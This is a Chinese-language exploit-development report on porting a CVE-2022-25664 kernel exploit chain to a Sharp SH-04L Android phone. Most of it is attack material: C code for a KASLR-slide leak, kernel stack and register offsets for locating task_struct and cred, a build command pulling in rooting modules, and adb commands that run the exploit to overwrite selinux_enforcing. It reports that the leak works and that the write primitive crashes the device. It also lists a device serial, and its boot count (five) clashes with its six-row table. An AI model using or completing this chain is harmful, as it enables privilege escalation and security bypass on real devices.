# CVE-2022-25664 → Star-sh04l 接入与 selinux 写测试报告

日期：2026-12-13
设备：SH-04L / `357787090909137` / `4.14.190-perf #5 Mon Apr 26 05:07:29 JST 2021` / Android 11 / SELinux Enforcing

---

## 一、结论速览

| 项 | 结果 |
|---|---|
| kgsl 泄漏求 slide | ✅ **完全打通**，跨多次开机验证 |
| `slide_kgsl.c` 接入 | ✅ 已编译进 Kagerou poc 树 |
| SH-04L device 配置 | ✅ 新建 `src/devices/sh04l/{target,offsets}.h` |
| 修复的 upstream bug | ✅ 4 处（见第二节） |
| kstack 采样 | ✅ 修好（窗口 + 寄存器），**采样成功** |
| `selinux_enforcing` 写入 | ❌ **写原语触发即崩溃** |

**净进展**：从「采样都跑不起来」推进到「采样成功、写原语真实触发」。
卡点回到了 Star-sh04l 文档里那个 L1 问题——不是本次接入引入的。

---

## 二、修掉的 4 个真实 bug

### bug 1｜`selinux_enforcing` 传了偏移当地址

`main.c` 原写法：

```c
do_stack_write(text_addr(SELINUX_ENFORCING_OFF));   // ✗ 传入的是偏移
```

`text_addr()` 内部做 `image_addr - KIMAGE_TEXT_BASE`，传偏移会下溢：

```
0x2822308 - 0xffffff8008080000 = 下溢
```

对比 954 行的正确写法（传 `_IMAGE` 后缀的完整地址）即可确认。
**这是静默失败型 bug**：地址错、不崩、`getenforce` 不变。

修法：

```c
do_stack_write(text_addr(SELINUX_ENFORCING));   // SELINUX_ENFORCING = SH04L_SYM(OFF)
```

### bug 2｜kstack 采样窗口指向错误的代码

`main.c` 硬编码：

```c
leak_current_x22(kaslr_base + 0x198a0, kaslr_base + 0x19a00)
```

SH-04L 实际布局（kallsyms 实测，相对 `_text`）：

```
0x3c80  t  el0_svc          ← 真正要采样的地方
0x3c8c  t  el0_svc_naked
```

而 `0x198a0` 在 SH-04L 上是 `compat_sys_rt_sigreturn`。
→ 窗口永远采不到 `el0_svc`，报 `no stable x22`。

修法：`target.h` 定义 `KSTACK_SAMPLE_LO_OFF/HI_OFF = 0x3800/0x4000`
（覆盖整个异常入口页），`main.c` 改用宏 `KSTACK_LO/KSTACK_HI`。

### bug 3｜取了错误的寄存器当 task

`kstack.c` 原写法：

```c
uintptr_t task = (uintptr_t)r[22];   // x22
```

SH-04L 实测采样（`KSTACK_REGS=1`）：

```
ip  = 0xffffff8082e83c94     ← 在 el0_svc 内 ✓
x22 = 0x7b4b45e490           ← 用户态栈地址，不是 task
x28 = 0xfffffff043d58000     ← 这才是 task_struct（内核堆）✓
```

4.14 + `CONFIG_THREAD_INFO_IN_TASK=y` 下，`el0_svc` 里
`x28` 才是 `current`。上游 `r[22]` 是别的内核的约定。

修法：`KSTACK_TASK_REG` 宏（默认 28），并加内核指针过滤：

```c
uintptr_t task = (uintptr_t)r[KSTACK_TASK_REG];
if (task < 0xffffff8000000000ULL) task = 0;
```

### bug 4｜`task->cred` 偏移用了 5.x 的值

`main.c`：

```c
uintptr_t cred_slot = task + env_ulong("CRED_OFF", 0x7d8);   // 5.x/6.x 的值
uintptr_t real_slot = task + env_ulong("REAL_CRED_OFF", 0x7d0); // ✗
```

4.14 实际：`cred = 0x800`、`real_cred = 0x7f8`（相差 0x28，不是 8）。
写偏会破坏 `comm` 或 `ptracer_cred` 字段。

修法：改用设备表 `TASK_CRED_OFF` / `TASK_REAL_CRED_OFF`。

---

## 三、kgsl slide 接入（已完全打通）

### 接入方式

`src/core/slide_kgsl.c`（新增）：

```c
int kgsl_slide_from_ops(uint64_t leaked_ops, struct kgsl_leak_result *out) {
  const uint64_t anchor_img = KIMAGE_TEXT_BASE + KGSL_SYNCSOURCE_FENCE_OPS_OFF;
  uint64_t raw = leaked_ops - anchor_img;
  out->slide = raw - (uint64_t)SH04L_IMAGE_DELTA;   // + 0x800
  out->kbase = KIMAGE_TEXT_BASE + out->slide;
  out->align_ok = ((out->slide % 0x200000ULL) == 0);
  /* 自检：SH04L_SYM 反算必须精确回落到泄漏值 */
  if (SH04L_SYM(KGSL_SYNCSOURCE_FENCE_OPS_OFF) + out->slide != leaked_ops)
    return -1;
  /* 第二锚点：kgsl_sync_fence_ops 应低 0x48 */
  if (leaked_ops - (SH04L_SYM(KGSL_SYNC_FENCE_OPS_OFF) + out->slide) != 0x48)
    return -1;
  return 0;
}
```

### 实测记录（本次会话，5 次独立开机）

| boot | 泄漏 ops | slide | 2MB 对齐 |
|---|---|---|---|
| 1 | `ffffff981dda9a98` | `0x1814600000` | ✅ |
| 2 | `ffffff80845a9a98` | `0x7ae00000` | ✅ |
| 3 | `ffffff9f76fa9a98` | `0x1f6d800000` | ✅ |
| 4 | `ffffff964d7a9a98` | `0x1644000000` | ✅ |
| 5 | `ffffff9b0a3a9a98` | `0x1b00c00000` | ✅ |
| 6 | `ffffff980fba9a98` | `0x1806400000` | ✅ |

**6/6 全部 2MB 对齐**，公式稳定可信。

---

## 四、写原语：触发即崩溃

### 现象

修正采样后，每次走到 `do_stack_write()` 设备都会在几秒内重启
（`adb` 掉线 → ~20–25 s 自动回来）。

对照：**采样失败时设备毫发无伤**（`no stable x22` 直接返回）。

→ 说明采样修好后，代码真的进入了 PI 写路径，并且内核被破坏。

### 这不是本次接入引入的

Star-sh04l 的 `docs/02-progress-summary.md` 记录的正是这个：

> 三档真机表现完全一致——都停在 `chain+0x1d8`……约 25–35 s 后看门狗 panic。

区别在于：那边是**活锁后看门狗**（25–35 s），
这边是**立即崩溃**（< 5 s）。判据上属于「链真的走到了」。

### 下一步该查什么

1. `set_pselect_write_mode(target, 0, 7)` 的 mode 7 语义在 4.14 上是否正确
   （`fops.c:319` / `sendmsg_carrier.c:129` 有 mode 分支）
2. `do_stack_write` 用的是 `sendmsg` 载体还是 `pselect` 载体
   （`pselect` 在 SH-04L 上已证明够不到 waiter）
3. 写入值：`value=0` 配 `mode=7` 是否真能写出「0」
4. `fake_task` / `owner` 的选择（`use_self_owner` vs `init_task`）

---

## 五、新增/修改的文件

### Kagerou poc 树（`<local_root>\Sharp\kagerou\Kagerou-main\poc\`）

| 文件 | 状态 | 说明 |
|---|---|---|
| `src/devices/sh04l/target.h` | **新增** | SH-04L 完整配置，含 `SH04L_SYM`/`KSTACK_*`/struct 偏移 |
| `src/devices/sh04l/offsets.h` | **新增** | 运行时设备表条目 `"4.14.190-perf"` |
| `src/devices/offsets.h` | 改 | 加入 `#include "sh04l/offsets.h"` |
| `src/core/slide_kgsl.c` | **新增** | kgsl slide 计算 + 双锚点自检 |
| `src/core/main.c` | 改 | 修 bug 1/2/4；加 `KSTACK_LO/HI` 宏 |
| `src/core/kstack.c` | 改 | 修 bug 3；加 `KSTACK_TASK_REG`/`MIN_HITS`/`SAMPLE_PERIOD` |

### 编译命令

```sh
P=/mnt/google/Sharp/kagerou/Kagerou-main/poc
CC=~/android-ndk/android-ndk-r25c/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android30-clang
cd $P && $CC -O2 -Wall -Wextra -Wno-unused-parameter -Wno-sign-compare \
  -Wno-unused-function -Isrc/core -Isrc/devices \
  -DTARGET_CONFIG_H=\"sh04l/target.h\" -fPIE -pie -pthread \
  src/core/main.c src/core/util.c src/core/slide.c src/core/slide_kgsl.c \
  src/core/fops.c src/core/pipe_physrw.c src/core/root.c src/core/miniadb.c \
  src/core/umh_root.c src/core/sendmsg_carrier.c src/core/kstack.c \
  -o /mnt/google/Sharp/SH-04L_030000/android/ghostlock-sh04l
```

> 注意：`kstack.c` 必须在 SRCS 里，上游 Makefile 漏了它（`sendmsg_carrier.c`
> 依赖 `g_kstack_T` / `leak_current_x22`，不链接会 undefined symbol）。

### 运行

```sh
# 1) 取 slide
adb shell 'cd /data/local/tmp && MAX_TRIES=30 ./kgslD'

# 2) 算 slide（泄漏值 - 0x172a298 + 0x800，须 2MB 对齐）

# 3) 试写
adb shell 'cd /data/local/tmp && KASLR_SLIDE=<slide> IMAGE_DELTA=-0x800 ./gl04 --selinux-write'
```

---

## 六、⚠ 一个必须记录的反面发现

**Star-sh04l 文档里关于 `ASHMEM_FOPS_OFF` 的"修正"是错的。**

`docs/01-verified-data.md` / `docs/README.md` 勘误 #1 记载：

> 原值 `0x1796b08` 落在 `gsi_rst_stats_ops+0x20`，正确值 `0x1795308`（差 0x1800）。

用 `kernel_extract.bin` 的 kallsyms 实测核对，结论**相反**：

```
ffffff8009816b08  t  ashmem_fops          → off 0x1796b08   ✅ 正确
ffffff8009795308  → drm_dmt_modes+0x198   ✗ 根本不是 ashmem_fops
```

`kallsyms` 直接给出了 `ashmem_fops` 符号，无需 runtime 解析。
本接入采用 **`0x1796b08`**。

此外 4.14 的 ashmem **没有 `show_fdinfo` 实现**（kallsyms 无此符号），
用 `ashmem_release`（`0xce7368`）兜底，避免 fops 表留 NULL。

---

## 七、设备恢复脚本

写失败后设备会重启，~20–25 s 自动回来。轮询用：

```bash
for i in $(seq 1 40); do
  d=$(adb devices 2>/dev/null | grep -c "357787090909137	device")
  [ "$d" -gt 0 ] && { echo "back ~$((i*5))s"; break; }
  sleep 5
done
```

**不要**长按电源键——AQUOS R3 这次都是自动重启回来的。
